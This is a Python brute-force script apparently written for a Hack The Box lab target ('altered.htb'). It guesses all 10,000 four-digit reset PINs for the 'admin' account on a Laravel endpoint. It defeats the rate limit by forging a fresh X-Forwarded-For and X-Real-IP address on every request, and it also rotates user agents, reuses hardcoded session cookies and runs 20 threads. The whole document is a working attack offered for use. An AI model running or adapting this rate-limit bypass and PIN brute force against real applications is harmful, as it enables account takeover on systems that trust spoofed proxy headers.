#!/usr/bin/env python3
"""
altered.htb /api/resettoken - FINAL fast brute force
XFF trusted by Laravel TrustProxies -> unique XFF per request = infinite quota.
No sleep. No rate-limit. Optional threading for even more speed.
"""
import requests, random, threading, time
from concurrent.futures import ThreadPoolExecutor, as_completed

TARGET       = "http://altered.htb/api/resettoken"
BASELINE_LEN = 5641

USER_AGENTS = [
    "Mozilla/5.0 (X11; Linux x86_64; rv:140.0) Gecko/20100101 Firefox/140.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Safari/605.1.15",
    "Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:122.0) Gecko/20100101 Firefox/122.0",
]

INIT_XSRF    = "eyJpdiI6IjJnMkVCTVlQd3ZBYU41aFdhRWZkdkE9PSIsInZhbHVlIjoiSjdoajA0T2YxKzBRNFV1RjE2R0YyU3VLcTFpcHRsWVFsaUk3ci9wZkxqZExkT1V3T0xyaElqb1FtbDNpdlhGRmxYUW1jR21Mc0tOZ2V2UlBhYklBUTZmalBiUm50NzRqSXNDM0R1ZmpjazkzRllTK3FtaU9IYTA5emZQbG1ndksiLCJtYWMiOiI4ZDRkYjY0M2RjZDI3MTc5NDQzNmM0YmVkM2UwNmZiZmE5OTdiODZlZmIyOTRmODIzMjllMDI4ZDVjMWU0ZjViIiwidGFnIjoiIn0%3D"
INIT_LARAVEL = "eyJpdiI6IjNTUEFpUzFTNnVpUldSVTM0Y1lLWGc9PSIsInZhbHVlIjoiYWkrVFIvaFlobHZQYnVSeklLaDFHTCtFbW4yV3ZHV1ljRnU1a2lJL1JOdDNGOXN3YnNuYmg3YnVqbzBmR2I4M3pMWmtxMGFtT1FHak5Nd25GYjFhV2IzTXU5VEhnVWY3aEo4WERjZ2RXelFnQ216d2VrMWE0WmVkcWJGSHBEdG4iLCJtYWMiOiJhZTg4NmQ3NzgzZmRjNWZkNTY1NjFlOTA5YWNjMTA1ZWE4YTA5OWRhNzljNjRhY2NiNjg5YmJhNDcyMDRiYjY1IiwidGFnIjoiIn0%3D"

BASE_HEADERS = {
    "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
    "Accept-Language": "en-US,en;q=0.5",
    "Accept-Encoding": "gzip, deflate, br",
    "Content-Type": "application/x-www-form-urlencoded",
    "Origin": "http://altered.htb",
    "Connection": "keep-alive",
    "Referer": "http://altered.htb/api/resettoken",
    "Upgrade-Insecure-Requests": "1",
}

_local       = threading.local()
_lock        = threading.Lock()
_found       = threading.Event()
_429         = 0
_total       = 0
_ip_counter  = 0   # global counter for unique IPs, thread-safe via lock


def next_ip():
    """Return a unique IPv4 for every call (uses global counter)."""
    global _ip_counter
    with _lock:
        n = _ip_counter
        _ip_counter += 1
    # 10.0.0.0 - 10.255.255.254 has 16M addresses; plenty for a run
    a = 10
    b = (n >> 16) & 0xFF
    c = (n >>  8) & 0xFF
    d = (n & 0xFF) or 1
    return f"{a}.{b}.{c}.{d}"


def get_session():
    s = getattr(_local, "s", None)
    if s is None:
        s = requests.Session()
        s.headers.update(BASE_HEADERS)
        s.cookies.set("XSRF-TOKEN", INIT_XSRF, domain="altered.htb")
        s.cookies.set("laravel_session", INIT_LARAVEL, domain="altered.htb")
        _local.s = s
    return s


def try_pin(pin, name="admin"):
    global _429, _total
    if _found.is_set():
        return None

    s = get_session()
    # UNIQUE XFF every single request -> every request gets its own 60/min bucket
    ip = next_ip()
    s.headers["X-Forwarded-For"] = ip
    s.headers["X-Real-IP"]       = ip
    s.headers["User-Agent"]      = random.choice(USER_AGENTS)

    try:
        r = s.post(TARGET, data={"name": name, "pin": pin}, timeout=10)
    except Exception as e:
        return None

    with _lock:
        _total += 1

    # keep session fresh
    if "laravel_session" in r.cookies:
        s.cookies.set("laravel_session", r.cookies["laravel_session"])
    if "XSRF-TOKEN" in r.cookies:
        s.cookies.set("XSRF-TOKEN", r.cookies["XSRF-TOKEN"])

    if r.status_code == 429:
        with _lock:
            _429 += 1
        return ("429", pin)

    # HIT detection
    if r.status_code != 200 or len(r.text) != BASELINE_LEN:
        _found.set()
        return ("HIT", pin, r.status_code, len(r.text), r.text[:4000])

    return None


def run(start=0, end=10000, threads=20, name="admin"):
    t0 = time.time()
    hit = None

    with ThreadPoolExecutor(max_workers=threads) as ex:
        futs = {ex.submit(try_pin, f"{i:04d}", name): i for i in range(start, end)}
        for j, fut in enumerate(as_completed(futs), 1):
            try:
                res = fut.result()
            except Exception:
                continue

            if res and res[0] == "HIT":
                hit = res
                print(f"\n🎯 HIT  pin={res[1]}  status={res[2]}  len={res[3]}")
                print(res[4])
                print("=" * 60)
                for f in futs:
                    f.cancel()
                break

            if j % 200 == 0:
                el = time.time() - t0
                print(f"[*] {j}/{end}  rate={j/el:.1f} req/s  429s={_429}  elapsed={el:.1f}s")

    el = time.time() - t0
    print(f"\n[*] {_total} istek, {el:.1f}s, {_429} tane 429, hit={bool(hit)}")
    return hit


if __name__ == "__main__":
    run(0, 10000, threads=20, name="admin")
